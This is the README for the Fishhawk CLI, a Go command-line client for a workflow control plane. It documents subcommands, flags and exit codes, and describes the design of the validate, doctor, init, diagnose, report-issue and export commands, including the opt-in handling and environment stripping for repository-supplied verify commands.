# fishhawk CLI

Command-line interface for the Fishhawk control plane. Wraps the HTTP API documented in `docs/api/v0.openapi.yaml` so users can drive runs from a terminal.

This directory is its own Go module (`github.com/kuhlman-labs/fishhawk/cli`) so it can be released independently of the backend and runner. Per ADR-014 (#78), the multi-module workspace lets each component carry its own version tag.

## Layout

- `cmd/fishhawk/` — the binary entrypoint. Subcommand dispatch in `main.go`, per-command flags in `run.go`, validate logic in `validate.go`.
- `internal/httpclient/` — typed wrapper around the backend API. Marshals `CreateRunInput`, decodes `Run`, surfaces `*APIError` for non-2xx responses.
- `internal/spec/` — workflow-spec validator. Embeds `workflow-v0.schema.json` (mirrored from `docs/spec/`; the schema-sync diff in CI fails if the copies drift) and runs JSON Schema validation locally so users iterate on errors before opening a PR.
- `internal/version/` — build-version package; `Version`/`GitSHA` are stamped via the `-X` pairs `scripts/release-ldflags fishhawk <version> <sha>` prints (an unstamped binary reports the version and `vcs.revision` Go recorded via `debug.ReadBuildInfo`, else `dev`; any stamp wins, #4139).

## Status

E6.1 (#55), E6.2 (#33), E6.3 (#34), E6.4 (#35), E6.5 (#36) shipped: scaffold + `run start`, `run status`, `run list`, `run cancel`, `run open`, `validate`. E18.1 (#332), E18.2 (#333), E18.3 (#334), E18.4 (#335), E18.5 (#336) added `plan approve`, `plan reject`, `run retry`, `audit list`, `audit tail`. E23.8 (#1388) added `deploy status`, `deploy approve`, `deploy reject`, `deploy rollback`. E25.9 (#1448) added `campaign start`, `campaign status`, `campaign list`, `campaign resume`. E29.3 (#1504) added `init`. E9.4 (#1607) added `export`. E32.3 (#1550) added `run watch`. E39.3 (#1708) added `token login` / `token list` (OAuth device-flow, user-bound tokens) and the local credential store. E33.5 (#1590) added `release preview`, `release prepare`, `release cut`, `release publish`. E54.55 (#3051) added `approve-review-gate`.

## Overview

Bare `fishhawk` now makes network reads and writes potentially sensitive results
to stdout. It used to print usage on stderr and exit 2. Use `fishhawk help`
or `fishhawk --help` for offline help. The overview never reads stdin.

`cli/cmd/fishhawk/overview.go` owns the root options as client configuration
outside the environment-name counts. The common token and backend settings
apply. The root `--timeout` defaults to 10s for the concurrent attention and work
reads. Named commands with the common flags default to 60s. Stored sign-in
refresh has its own 30s limit before the reads, for up to about 40s by default.
A positive `--timeout` changes only the read window.

- `fishhawk --repo acme/app` matches exactly, including case. By default all
  visible repositories count, independent of Git origin. The filter runs
  after the global 500-entry attention and 200-entry work limits. A cut page
  can hide matches and an unresolved escalation is withheld under a filter.
- `fishhawk --short` gives one line such as
  `Two things need you. One more piece of work to check. 0 moving. Checked 14:05.`
  Text uses local HH:MM with the date on other days.
- `fishhawk --json` gives one object per line and excludes `--short`.
- `fishhawk --watch` checks immediately and again 30s after each result,
  refreshing credentials as needed. Each round appends a new block after a
  blank line or a single short or JSON line. It retries incomplete reads and
  remembers only the last complete time in this process. During reads and
  waits, SIGINT or SIGTERM returns the last emitted status, initially 3.
  Refresh and writes use normal signal handling, so Ctrl-C can terminate
  them with SIGINT (usually shell status 130). Closed stdout can end with SIGPIPE.

Decisions include crew escalations. Work waiting for a person without a
decision for that exact repository and run ID appears separately as **to
check**. The two reads can reflect different instants. With split work the
child's decision and the parent run can describe the same wait. Never add
the counts. The headline also counts failed, quiet and unknown work. Moving
includes starting and groups active work by step. Waiting and work yet to
start stay separate. Shipped covers the past 24 hours.

Captain requests show a qualified pointer such as
`DECISION acme/app D7, waiting 8 min` and a positive block count if present.
Use `fishhawk inbox` for request text. A damaged request cannot contribute
a confirmed decision. Clarifications say “the planner has questions” beside
the run title. All formats omit questions, defaults and crew prose.

Incomplete results retain readable rows with counts known so far. Follow
the remedy on stdout. Retry a timeout with a larger `--timeout`, check
`FISHHAWK_BACKEND_URL` or start `fishhawkd` if unreachable, and use
`fishhawk token login` for a rejected sign-in. Check a cut or unavailable
inbox with `fishhawk inbox`. An unreported captain inbox keeps returning 3
until the sign-in or server changes. Use a captain credential with
`read:audit` or ask your administrator to enable the inbox.

| JSON field | Meaning |
|---|---|
| `complete`, `summary` | Boolean result and the short line as a string. |
| `checked_at`, `last_complete_at` | RFC3339 observation time and last complete check in this process, or null before success. |
| `repo`, `next` | Repository filter and suggested read command, each a string or null. |
| `gaps` | Array of objects with `source`, `reason` and `remedy` strings, for example `captain_inbox` with `not_reported`. |
| `needs_you`, `to_check`, `not_moving` | Ordered arrays of known rows with labels, available identifiers and times. Empty arrays can accompany gaps. A request can have `"label":"DECISION"`, `"repo":"acme/app"`, `"id":"D7"`, RFC3339 `since`, a positive integer `open_blocks` and `"pointer":"fishhawk inbox"`. Crew ages use integer `age_seconds`. |
| Row `title` | External issue and run titles are not checked by Fishhawk. This string removes controls, format characters and line and paragraph separators. Text quotes it on one line and escapes quotes and backslashes. Titles never supply command arguments. |
| `moving`, `waiting` | Objects or null when unread. Moving has integer `total`, `starting` and a `steps` map of counts. Waiting counts `waiting` and `not_started`. |
| `shipped_24h` | Integer count or null when unread. |

Root exit codes

- `0` complete, even with decisions or stalled work
- `1` output failure
- `2` usage error
- `3` incomplete answer

For `fishhawk run watch` only, `3` means `amendment_pending` and `4` means timeout.

## Subcommands

```
fishhawk run start    --repo R --workflow W --workflow-sha S [--trigger-ref REF] [--upstream-run-id UUID] [--applies-to-override --applies-to-override-reason WHY]
fishhawk run status   <run-id> [--output text|json]
fishhawk run list     [--repo R] [--workflow W] [--state S] [--limit N] [--cursor C]
fishhawk run cancel   <run-id>
fishhawk run open     <run-id> [--print-url]
fishhawk run retry    <stage-id> [--output text|json]
fishhawk run watch    <run-id> [--stage TYPE] [--until terminal|amendment|any] [--poll N] [--max-duration D]
fishhawk plan approve <run-id> [--plan-artifact-id ID] [--reason R] [--output text|json]
fishhawk plan reject  <run-id> [--plan-artifact-id ID] [--reason R] [--output text|json]
fishhawk approve-review-gate <run-id> --attest A [--output text|json]
fishhawk token login  [--provider github|gitlab] [--client-id ID] [--adr-ratify]
fishhawk token login  --oauth [--oauth-client-id ID]
fishhawk token list
fishhawk deploy status   <run-id> [--output text|json]
fishhawk deploy approve  <run-id> --environment ENV [--override-freeze] [--reason R] [--output text|json]
fishhawk deploy reject   <run-id> [--reason R] [--output text|json]
fishhawk deploy rollback <run-id> [--output text|json]
fishhawk release preview --repo R --from REF --to REF [--output text|json]
fishhawk release prepare --repo R --from REF --to REF --stage-id UUID [--output text|json]
fishhawk release cut     --repo R --run-id UUID --artifact-id UUID --version V [--stage-id UUID] [--bump-level L] [--output text|json]
fishhawk release publish --repo R --tag T --run-id UUID --artifact-id UUID [--stage-id UUID] [--output text|json]
fishhawk campaign start  --repo R --epic E [--pause-policy P] [--operator-agent <json|@file>] [--output text|json]
fishhawk campaign status <campaign-id> [--output text|json]
fishhawk campaign list   [--repo R] [--state S] [--limit N] [--cursor X]
fishhawk campaign resume <campaign-id> [--output text|json]
fishhawk audit list   <run-id> [--category C] [--stage UUID] [--limit N] [--cursor X] [--output text|json]
fishhawk audit tail   <run-id> [--interval D] [--output text|json] [--max-polls N]
fishhawk inbox        [--repo R] [--state S]
fishhawk inbox answer <ID> <choice> [--repo R] [--text TEXT] [--reason REASON] [--yes]
fishhawk inbox dismiss <ID> --reason CODE [--note NOTE] [--repo R] [--yes]
fishhawk diagnose     <run-id> [--output text|json]
fishhawk report-issue <run-id> [--kind bug|feature] [--description T] [--include-free-text] [--output text|json]
fishhawk export       [--from RFC3339] [--to RFC3339] [--repo owner/name] [--run UUID]... [--limit N] [--csv] [--out PATH]
fishhawk init         [--preset low|medium|high] [--shape app|config-only] [--working-dir D] [--budget-usd N] [--single-reviewer] [--human-gates ids] [--force] [--repo owner/name] [--project-number N] [--project-owner login] [--gitlab-project group/project] [--skip-mcp-register]
fishhawk validate     [--emit-resolved] [path]  # default: .fishhawk/workflows.yaml
fishhawk migrate-spec [path] [--out PATH | --in-place | --report-only]   # workflow-v1 -> v2 codemod
fishhawk doctor       [--repo owner/name] [--working-dir D] [--runner-binary P] [--spec-only] [--run-verify-command] [--skip-verify-command] [--verify-timeout D]
fishhawk version
```

`validate` checks a workflow spec in two tiers, matching the backend. It resolves workflow-v2 same-document reuse, runs the version-routed JSON Schema (v0/v1/v2), and mirrors the backend's semantic sweeps the schema can't express — agent_version ranges, reviewers.authority, applies_to, escalations, the `review_conventions` family (ADR-068 / E55.2 / #2243) and the `reviewer_personas` family (ADR-084 / E55.8 / #3753) — and, since E52.13 / #2323, **resolves stage references**: duplicate stage ids, the `needs:` shorthand, and `inputs[].from_stage` referent/ordering, reported at the identical paths the backend uses at run creation. What stays backend-only is the stage-BINDING class (type/executor/constraint, produces-artifact, plan `schema: standard_v1`, and the `max_autonomy` no-op check), which surfaces server-side at run creation. On success it prints `<path>: OK` plus a line naming that residual; exit 0 on valid, 1 on validation errors, 2 on usage/I/O errors. Both semantic sweeps (agent_version/applies_to/escalations/review_conventions/reviewer_personas and stage-reference resolution) iterate a document's workflows in sorted name order (E60.11 / #2944), so a document with defects in several workflows reports the same entry sequence on every run over the same bytes — the output is diffable and safe to snapshot; this is INTRA-CLI determinism only, and the pre-existing CLI-vs-backend divergence (the CLI collects errors within the semantic sweeps, the backend returns the first) is unchanged and stays out of scope.

For workflow-v2 `forge_checks.wait`, standalone JSON Schema checks syntax
only. Immediately after the schema passes, `validate` checks representability
and the inclusive 1m–24h range, matching backend admission. A refusal at
`/forge_checks/wait` stops validation before the workflow, stage, graph and
charter checks. `--emit-resolved` skips validation. The CLI does not judge
declaration eligibility.

**`review_conventions` is a raw-map port of `backend/internal/spec/review_conventions.go` (E55.2 / #2243).** `cli/internal/spec/review_conventions.go` re-implements the backend's three rungs over the yaml.v3 tree, at the backend's positions in the sweep: the per-entry DECLARATION checks (canonical repo-relative `path`, the `applies_to` `change_kind` refusal, then the shared `Predicate.Validate`) before the workflow loop; the per-stage checks (`reviewers.conventions` only on a `plan`/`implement` stage, every name declared, an agent reviewer configured) after `reviewers.authority`; and the unreferenced-entry check after the loop. Every rejection text is a byte-identical copy of the backend's constant, held by `TestReviewConventionsMessageParity` (reads both source files, requires the same declaration set line for line). The parity proof surface is the shared corpus `docs/spec/review-conventions-fixtures.json`, mirrored into `cli/internal/spec/testdata/` by `scripts/sync-schemas`: `TestReviewConventionsCorpus_CLIMatches` runs every row through `ValidateBytes` and `backend/internal/spec`'s `TestReviewConventionsCorpus_BackendMatches` runs the same rows through `ParseBytes`, each semantic row asserting the identical path and message on both sides. Each rejection row triggers exactly one rule, so the CLI's collect-every-error list and the backend's first error are comparable; a multi-error document is outside the parity claim. One reuse asymmetry is load-bearing: the backend resolver deletes `defaults` after folding while this package keeps it, so the unreferenced check counts selections on `workflows/*/stages/*/reviewers/conventions` only (corpus row `selected-only-in-unused-defaults`). The CLI validates the grammar only; `SelectReviewConventions` (which conventions attach to a change) stays backend-only.

**`reviewer_personas` is the same kind of raw-map port, of `backend/internal/spec/reviewer_personas.go` (ADR-084 / E55.8 / #3753).** `cli/internal/spec/reviewer_personas.go` runs each rung immediately after its `review_conventions` sibling, as the backend does: the per-persona DECLARATION checks (canonical `remit.path` through the same `reviewConventionPathReason`, then the persona `agent.agent_version` range) after the conventions declarations; the per-stage checks (`reviewers.personas` only on a `plan`/`implement` stage, every name declared, an agent reviewer configured) after the conventions stage checks; and the unattached-persona check after the conventions reference check — which counts escalation `require.reviewers` attachments as well as stage ones (E55.9 / #3754). Every rejection text is a byte-identical copy held by `TestReviewerPersonasMessageParity`, and the per-rule proof is the `persona-*` rows of the same shared corpus, run through `ValidateBytes` here and `ParseBytes` in the backend. The counting rule for an attachment inherited through `defaults.reviewers` mirrors the conventions port exactly: the unattached check counts `workflows/*/stages/*/reviewers/personas` ONLY, never a `defaults` block — an inherited attachment has already been folded onto the stage by `resolveV2Reuse` and counts there, and one made only in a `defaults` block every stage overrides counts nowhere, on both validators (corpus rows `persona-defaults-inherited` and `persona-attached-only-in-unused-defaults`). `SelectReviewerPersonas` and the remit declaration-site string stay backend-only. **The escalation `require.reviewers` rungs (ADR-084 D2(c) / E55.9 / #3754) ride `checkEscalations`** (`checkEscalatedReviewers`, `cli/internal/spec/validate.go`), in the backend's position — after the approvals rungs, before the plan-stage `match.paths` rung: an undeclared name, no `plan`/`implement` stage with a non-empty `reviewers.agents` list, then the no-op (every such stage already lists the persona in `reviewers.personas`), each with the backend's byte-identical text (`*EscalationReviewer*` constants in `reviewer_personas.go`, in the same parity test). The sweep still emits ONE entry per escalation: the pre-require-rung error count gates both the reviewers rungs and the paths rung (`TestEscalationReviewers_CollectsOneEntryPerEscalation`); the per-rule proof is the `persona-escalation-*` corpus rows.

Since E54.11 / #2801 `validate` also enforces the **mandatory-charter rule** statically, but only for a workflow that produces a `grooming_report` (the structural discriminator, not the workflow name). For such a spec it reads the sibling `work-management.yaml` (resolved beside the validated spec, the conventional `.fishhawk/` layout), validates it against the canonical `work-management-v0` schema the CLI now mirrors, and refuses — exit 1, one stderr line per grooming workflow, the same `MsgFmtCharterRequired` text run admission renders — when no `charter:` block with a non-empty `path:` is declared. **An absent conventions file means the shipped default, which declares a charter, so a repo that ships no `work-management.yaml` validates green** (the analogue of run admission's `ErrNotFound → workmgmt.Default()` fallback; `TestDefaultCharterPathMatchesShippedDefault` pins the coupling). The three refusal reasons are distinguishable — `charter_absent`, `charter_path_empty`, and `conventions_unavailable` (the last carries an extra "could not be read" clause). Run admission remains the **load-bearing** enforcement point; this is an earlier warning, never a substitute. The one-line-per-grooming-workflow refusal is pinned end to end by `TestRunValidate_Charter_TwoGroomingWorkflows_RefusesEachInSortedOrder`, which asserts both lines in `WorkflowsRequiringCharter`'s sorted order. The `cerr != nil` branch after `WorkflowsRequiringCharter` in `runValidate` is deliberately left untested: `spec.ValidateBytes` already parses the same bytes first through the shared `decodeAndResolve` prefix, so an input reaching that branch would demonstrate the two calls had diverged, not that the branch was covered (#2996).

`--emit-resolved` (E52.22 / #2351) turns `validate` into an **emit-only** mode: it resolves workflow-v2 same-document reuse via `spec.ResolveReuse` and writes the RESOLVED document to stdout and nothing else, so it pipes into a bare schema validator that would otherwise reject a reuse-bearing spec:

```sh
fishhawk validate --emit-resolved .fishhawk/workflows.yaml \
    | check-jsonschema --schemafile docs/spec/workflow-v2.schema.json \
        --default-filetype yaml -
```

`--default-filetype yaml` is required because `check-jsonschema` assumes JSON on stdin. **Stdout purity is the contract**: the `<path>: OK` line and the residual-scope line are suppressed, and the loss warning naming what the re-marshal drops (comments, key order, anchors — the output is machine-readable only and must never be written back over the source) goes to **stderr**. The resolved bytes are the LAST write and the ONLY stdout write on the path, so a failure can never leave a truncated half-document on the pipe: a resolution failure exits 1 with the error on stderr and stdout EMPTY, and a missing/unreadable file exits 2 with stdout EMPTY. **A failed or short stdout write is reported, never swallowed**: a consumer that closed the pipe early or a redirect to a full disk exits 2 with the underlying error named on stderr, so a truncated document is never handed to a consumer under exit 0 (both halves of the write result are checked — a short count with a `nil` error violates the `io.Writer` contract but costs one comparison to refuse). A routed major below 2 carries no reuse primitives and comes back semantically unchanged (key order and comments still differ — the passthrough is semantic, not byte-for-byte).

**Emit RESOLVES without VALIDATING.** It deliberately runs neither `spec.ValidateBytes` nor the E54.11 static charter check, so a zero exit means *resolvable*, not *valid*. The residual is deliberate and worth stating plainly: **an operator who pipes to `check-jsonschema` gets schema validation ONLY — not the mandatory-charter rule, and not the stage-reference sweeps (duplicate ids beyond the resolver's own check, `needs:`, `inputs[].from_stage`).** `fishhawk validate` without the flag remains the authority; the pipe form is a way to get a *second, independent* schema reader's verdict on a document the bare schema could not otherwise parse, never a replacement for the CLI's own gate.

**The static check reads the LOCAL working tree; run admission reads the forge-fetched conventions at the run's ref.** So on a dirty or diverged checkout the two can legitimately disagree, and the direction of any divergence is deliberate: **the CLI can be LESS strict than run admission, never more.** A false-green is a missed early warning (cheap); a false-red would block a spec the product accepts (the worse failure for an advisory check). Concretely, the CLI validates the conventions file against the canonical schema but does **not** reproduce the backend's cross-field *semantic* checks (the mandatory-field trio, provider-connection requirements, ADR numbering) — those live in Go, not the schema, so the CLI is a second *consumer* of the schema, never a second *author* of the rules. A conventions file that violates only a semantic rule is therefore admitted by the CLI though run admission refuses it: a documented, intentional residual (`TestValidateConventionsDocument_SemanticGapAdmitted`).

`doctor` runs the local-loop preflight: it checks the Docker stack (daemon, postgres, rustfs), backend reachability + token acceptance, the committed workflow spec, the charter document, the runner binary, MCP registration, the git remote/working tree, `gh` auth, and cross-binary version/schema drift, then six **host-environment** rungs (E83.55 / #4088, #5227) — **checkout location** (iCloud Desktop & Documents sync: a synced `~/Documents`/`~/Desktop` checkout, `* N` conflict copies, dataless evicted files), **golangci-lint pin**, **go toolchain pin**, **host load**, **orphaned shells** and **local CA trust** (an https loopback `--backend-url` with no usable `NODE_EXTRA_CA_CERTS`) — which are WARN-ONLY (they never return `fail`) and report `ok` with a `skipped — ` detail where they do not apply (non-macOS, no pin site in the checkout or a pin that is not version-shaped, no readable load average, no `ps`, a plain-http or non-loopback backend); `--spec-only` runs none of them. Each rung prints `ok` / `warn` / `fail` plus a remediation hint; the command exits non-zero if any rung fails (warnings alone still exit 0). Contract: § "Host-environment rungs" below.

Several rungs recognise the transports and credential classes an *external* repo onboarding to a running backend over HTTP-MCP/OAuth actually uses, so they do not fail a legitimately-onboarded repo (#2480): the **token valid** rung resolves the same credential ladder `newClient` uses (`--token` / `$FISHHAWK_TOKEN` > the stored credential from `fishhawk token login`) and probes with whatever it finds — an `fho_` OAuth token passes, an unrecognized prefix is still probed (the prefix labels the class for display, it does not gate admission), and no CLI credential at all is a **warn** (an MCP/OAuth loop needs none) rather than a fail. Its detail names the source — `--token` when the flag was set on the command line (even with the same value as the environment), `$FISHHAWK_TOKEN` when the value came only from the environment, or the stored login — plus the prefix class and the subject and credential kind the readiness endpoint reports (`scopes.subject` / `scopes.credential_kind`, #5227), e.g. `accepted — operator token (fhk_) via $FISHHAWK_TOKEN; acts as github:alice (static)`. When readiness did not answer it says `subject unknown: readiness did not answer (pass --repo)`; when readiness answered without a subject (an anonymous caller, or a fishhawkd that predates the fields) it says readiness reported no subject. When `$FISHHAWK_API_TOKEN` is set in doctor's environment, every branch adds a hint: a `fishhawk-mcp` launched from that shell acts as that token, not as the stored login, and `fishhawk_doctor`'s `credential` rung reports which credential the MCP server uses. The CLI never probes, classifies or prints that variable's value, and no rung prints any token. A successful readiness probe (HTTP 200 **and** a decodable body — a malformed 200 is not an answer) outranks the local token rung, so an OAuth/cookie identity that 403s on `/v0/runs` while being adequate per `/v0/onboarding/readiness` degrades to warn, not fail; the server-side **token scope adequate** rung stays the authority on scope. **MCP registered** parses `claude mcp list` and matches an HTTP-transport registration (`fishhawk-http: https://host/mcp (HTTP)`) by name or by a host:port + `/mcp` backend-URL match, alongside the stdio shim, and degrades to warn when the `claude` CLI is unavailable. A `list` match on an HTTP/SSE registration whose URL is https on a loopback host (`localhost`, `127.0.0.0/8`, `::1`) downgrades to **warn** when `NODE_EXTRA_CA_CERTS` is unset or names no regular file, with the same hint as the **local CA trust** rung (`localCATrust`, shared): the registration exists, but a `claude` launched from this environment fails MCP calls with `unable to verify the first certificate`. A `claude mcp get` fallback match carries no parseable URL and is not CA-checked. **runner binary found** mirrors the MCP dispatch path's resolution order (input > `$FISHHAWK_RUNNER_BIN` > a `fishhawk-runner` sibling of *this CLI binary*, a proxy for the serving binary's sibling > PATH > repo `bin/`) and warns — not fails — when every tier misses, since the CLI process cannot observe the serving binary's directory. **backend SHA drift** skips outright when the working dir is not the backend's own source checkout (a `backend/cmd/fishhawkd` dir + a root `go.work`), because comparing fishhawkd's build SHA to an unrelated repo's HEAD is a category error. The invariant across every relaxation: a repo whose GitHub App is not installed still **fails** with a non-zero exit.

Since E48.58 / #2485 `doctor` also carries a **verify command** rung that, under `--run-verify-command`, actually EXECUTES the spec's configured `executor.verify.command` — every distinct one — in a throwaway detached git worktree at HEAD, the same shape the runner provisions for its committed-tree verify gate. A fresh worktree materializes only *tracked* files, so a command that depends on a gitignored build artifact, a downloaded toolchain, a generated protobuf, or a `//go:embed`ed binary fails here in seconds instead of after an implement pass has been paid for. A non-zero exit or a timeout is a **fail** naming which command failed, its exit status, the throwaway worktree path, and a bounded tail of the captured output; an absent verify block, an unresolvable spec, an unavailable git worktree, an absent `--run-verify-command`, or `--skip-verify-command` is a **warn**, never a fail (the preset explicitly permits removing the verify block). `--verify-timeout` (default `5m`) caps how long *each* command may run — the spec's own `executor.verify.timeout` wins only when it is shorter, so a preset's `15m` gate cannot silently turn `doctor` into a quarter-hour command. Since E48.73 / #2505 that same effective cap also sizes the throwaway worktree's PROVISIONING budget (cap + a fixed 30s of checkout headroom, per candidate, held strictly separate from the command's own cap), so no part of the rung runs unbounded.

**This rung executes a command read from the repository's committed workflow spec, so execution is opt-in and off by default.** Every other rung reads bytes or queries a service; this one runs a string supplied by the checkout under inspection, and `doctor` is what an operator runs *first* — including against a repository they have just cloned and not yet read. Running it by default would make `fishhawk doctor` a code-execution primitive for anyone who controls a repo's `.fishhawk/workflows.yaml`, on the operator's own machine — a strictly higher-value execution context than the runner's, and one where nothing in the CLI bounds the child's network egress. So the rung warns until you pass `--run-verify-command`, and `--skip-verify-command` is the opt-out that wins over it (so an alias or wrapper script that opts in can be overridden on a single invocation). When it does run, that child gets a **stripped environment** — the same default-deny allow-list the runner applies to the identical `sh -c <verifyCmd>` gate child (ADR-029 / #650 item 4) — so it sees `PATH`/`HOME`/locale/temp essentials plus the Go toolchain vars (an explicit Go-name set — `verifyEnvAllowGo` — plus `CGO_*`/`LC_*`, with URL userinfo redacted out of `GOPROXY`-style values) and never the operator's `FISHHAWK_API_TOKEN`, forge token, or agent API keys. The Go rung is an explicit NAME set rather than a bare `GO*` prefix because that prefix also admitted `GOOGLE_API_KEY`/`GOOGLE_APPLICATION_CREDENTIALS` — far more likely to be present on your own machine than on the runner — which a `GOOGLE_` deny prefix now drops belt-and-suspenders (#2504). `GOLANGCI_LINT_CACHE` **is** allow-listed here, so a verify command that runs golangci-lint keeps your inherited cache location (it is a path, not a secret); the runner drops it only because `withIsolatedLintCache` re-supplies its own per-invocation value. The two allow/deny sets are kept byte-identical with the runner copy (`runner/cmd/fishhawk-runner/gateenv.go`) by a cross-checking test.

`--spec-only` runs just the three environment-free rungs — **workflow spec present** (schema validity), **charter document** (the charter resolved from `charter.path`, falling back to `.fishhawk/charter.md`, exists, is non-empty and carries at least one rubric row in the grooming reader's `| **V1** | <line> |` shape; absent is a warn, empty/rubric-less/escaping-path a fail — #3718) and **execution path configured** (every stage declares an executor *on the resolved document*, so a workflow-v2 stage that inherits its executor from a `defaults` block or an `extends` base counts) — and skips every docker/backend/token/MCP/git/gh/host-environment/onboarding rung. It is the fresh-repo quick-validate path: a repo whose sole Fishhawk artifact is a generated `.fishhawk/workflows.yaml` exits 0 (the charter rung warns) with no local Fishhawk environment, while a missing or schema-invalid spec still fails closed (exit non-zero). Use it right after `fishhawk init` to confirm the scaffolded spec is valid before wiring up the backend, token, and execution path.

Since E29.5 `doctor` also runs a per-repo **onboarding preflight** — the prerequisites that make a repo *look* onboarded but wedge on the first run. Four rungs are read from the backend readiness endpoint (`GET /v0/onboarding/readiness`): **app installed** (the Fishhawk GitHub App on the target repo), **reviewer available: `<provider>`** per spec-declared reviewer (carrying the adapter's missing-env hint; since #3578 also the model-id verdict — an authoritatively-rejected model fails with the did-you-mean, an unverifiable or unpriced model warns), **token scope adequate** (the run-driving scope subset, with the missing scopes named), and **workflow spec (committed) valid** (the spec on the repo's default branch parses + validates). Since E45.94 / #3646 the backend also serves a **work-item provider registered** rung, and it is the onboarding rung that can FAIL the command: it reports whether the work-item provider this repo's `.fishhawk/work-management.yaml` conventions resolve to is actually registered on the deployment, and a resolved-but-`unregistered` provider is rendered as a **fail** — not as data — because campaigns, `fishhawk_file_issue` and the whole backlog-grooming loop respond `501 provider_unimplemented` on such a deployment. So an operator running `fishhawk doctor` against a deployment that never had a work-item provider wired will now see a **non-zero exit** where the command previously reported all-green; that is the change's intent. `unknown` (the repo's conventions could not be resolved) is read FAIL-CLOSED and renders a **warn** whose remediation states explicitly that it is not evidence the provider is unregistered, and an absent key (an older fishhawkd) draws NO rung at all. A fifth rung, **execution path configured**, is checked client-side against the discovered `.fishhawk/workflows.yaml` *after resolving same-document reuse* (`spec.ResolveReuse`, #2340), so a workflow-v2 stage that inherits its executor from a `defaults` block or an `extends` base counts as configured; it fails when *any* resolved stage declares no executor, naming the unconfigured stage(s). The onboarding rungs target the repo named by `--repo owner/name`; when omitted it is auto-detected from the working dir's git origin, and an unresolved repo degrades to a single warning rather than failing the command. See `docs/onboarding.md` for the full check list and remediations.

`init` is the primary onboarding surface: it scaffolds a repo for Fishhawk in one command. It resolves the repo root (walks up from `--working-dir` to the `.git` boundary), writes a schema-valid `.fishhawk/workflows.yaml` from `--preset` (low/medium/high, default medium) and `--shape` (app/config-only, default app; `config-only` seeds a config- or docs-only repository with no test entrypoint — the implement stage omits `verify`, drops `tests_added_or_updated`, keeps `ci_green` and raises `max_files_changed`) plus optional deltas (`--budget-usd` overrides the weekly advisory cost ceiling; `--single-reviewer` drops the second agent reviewer, leaving one per stage; `--human-gates id,id` keeps human gates only on the named stages), then (E74.3 / #3718) writes the charter SKELETON `.fishhawk/charter.md` (section structure + stable rubric ids, every body a fill-me-in marker — the charter is human-authored), the operator overlay `.fishhawk/operator.yaml` and the work-management config `.fishhawk/work-management.yaml` (provider from the detected forge: a github.com origin → `github_projects`, a GitLab-host origin or `--gitlab-project` → `gitlab`, anything else degrades to `github_projects` and says so; without `--project-number` the GitHub `project:` block is written commented and `init` names the missing field; `--project-owner` overrides the detected owner), and ensures the managed agent-docs bridge (AGENTS.md block + CLAUDE.md `@AGENTS.md` import). It reuses the E29.1 preset generator (which validates its output and fails closed on an invalid delta), the `internal/scaffold` package and the E29.2 bridge package. **Every write is idempotent and reported per file** (`created` / `skipped-existing`): an existing `.fishhawk/workflows.yaml` is reported `skipped-existing` and init exits 0 (before #3718 it exited non-zero); `--force` regenerates the spec ONLY — the scaffold writer has no force parameter, so an existing charter is never touched. `init` then registers the MCP server over HTTP at `<--backend-url>/mcp` with a detected agent CLI (`claude mcp add --transport http fishhawk-http …`; Codex-only prints `codex mcp add fishhawk-http --url …`; none, or `--skip-mcp-register`, prints the command; a failed add is a warning), prints the next steps local execution path first — fill the charter, run `fishhawkd`, issue an operator token, install the GitHub App (GitHub targets), `fishhawk run start --runner-kind local` + `fishhawk runner start` — with the GitHub Actions path (`.github/workflows/fishhawk.yml`, `vars.FISHHAWK_BACKEND_URL`, reviewer API-key secrets) as the labelled alternative, and closes by running the `doctor` preflight. A `doctor` failure does not fail `init`: the scaffold succeeded, so `init` reports the issues and still exits 0. See `docs/onboarding.md` for the full flow.

`diagnose` prints a run's **product-facts-only** diagnostic bundle (`GET /v0/runs/{id}/diagnostics`): run id, stage states, the failing stage's category + audit surface, audit sequence range, build versions + git SHAs, workflow spec hash, and runner kind. It is pure read — the bundle carries no diffs, paths, prompts, or free text, so it is safe to attach to an upstream Fishhawk product report.

On a **stuck** run the bundle also carries a `wedge context` section naming why (#1737): red required-check names, the campaign item's state and how many sibling items are blocked waiting on it, and a fan-in `slice_integration_conflict` marker. It is structured-only on the same terms as the rest of the bundle, and **omitted entirely** on a run with no wedge shape — a healthy run's `diagnose` output is unchanged by it.

`report-issue` files a deduped, audited **upstream Fishhawk product** bug or feature request (`POST /v0/runs/{id}/product-reports`), carrying the run's auto-collected diagnostic bundle. The destination is the fixed product repo, not the run's repo. By default the report carries **product facts only**. The dedup fingerprint is keyed by report **shape** (#3233): a failing run keys on the failure tuple (unchanged), while a healthy run (no failing stage) keys on the workflow plus a digest of the consented description, or — with no free text — on the run id, which files fresh with no dedup search. A dedup hit appends an occurrence comment instead of opening a duplicate. The text output adds a `matched on:` line naming the keying (`kind` + the component names), and a `dedup: not searched` line on the healthy, no-free-text case. Operator free text (`--description`) crosses the egress boundary **only** with the explicit `--include-free-text` consent flag, and is run through secret-redaction server-side first — without the flag the description is dropped with a warning. Egress requires the run's own run-bound token, and a per-repo `product_feedback` kill-switch returns `product_feedback_disabled`.

`export` assembles a **complete** compliance export for external verification (`GET /v0/audit/export`, or `GET /v0/audit/export.csv` with `--csv`). The two endpoints bound each page to whole runs and ride the partiality signal on response headers (`X-Fishhawk-Export-Complete` / `X-Fishhawk-Export-Next-Cursor`) because the JSON body is the verifier's strict three-field Export v1 shape (`{schema, exported_at, runs}`, decoded with `DisallowUnknownFields`) and cannot carry a cursor field. `export` follows that continuation automatically: it fetches pages until the server reports complete, unions the per-page `runs` maps byte-for-byte (each run subtree is kept as raw JSON so the entry hashes and signatures still verify), and emits ONE assembled file that is exactly the verifier's Export v1 wire shape. The global (run-less) chain partition rides the first page only under the reserved nil-UUID key, so the union is disjoint; a run key appearing on two pages, or a page reporting incomplete with no continuation cursor, is a hard error rather than a silent merge or an infinite loop. `--csv` concatenates the CSV pages instead, keeping only the first page's header row. Filter selection is server-authoritative: pass `--run UUID` (repeatable) **or** the `--repo`/`--from`/`--to` filter shape — the two modes are mutually exclusive and the CLI renders the server's `validation_failed` verbatim rather than pre-checking. `--out PATH` writes the assembled file atomically (temp file + rename), so a mid-pagination failure never leaves a partial file at the destination; without `--out` the export streams to stdout.

### External verification

`export` is the producer half of the audit-grade external-verification flow (ADR-008 / ADR-054):

1. Issue a `read:audit-export`-scoped token for the auditor (or run `export` yourself with an operator token).
   `fishhawk export` needs a human token (holding `read:audit-export`) or a human session: agent identities, including `operator-agent/` tokens, are refused `403 audit_export_requires_human` (#6009).
2. `fishhawk export --from <RFC3339> --to <RFC3339> --repo owner/name --out export.json` (or `--run <UUID>` for an explicit set; add `--csv` for the spreadsheet rendering).
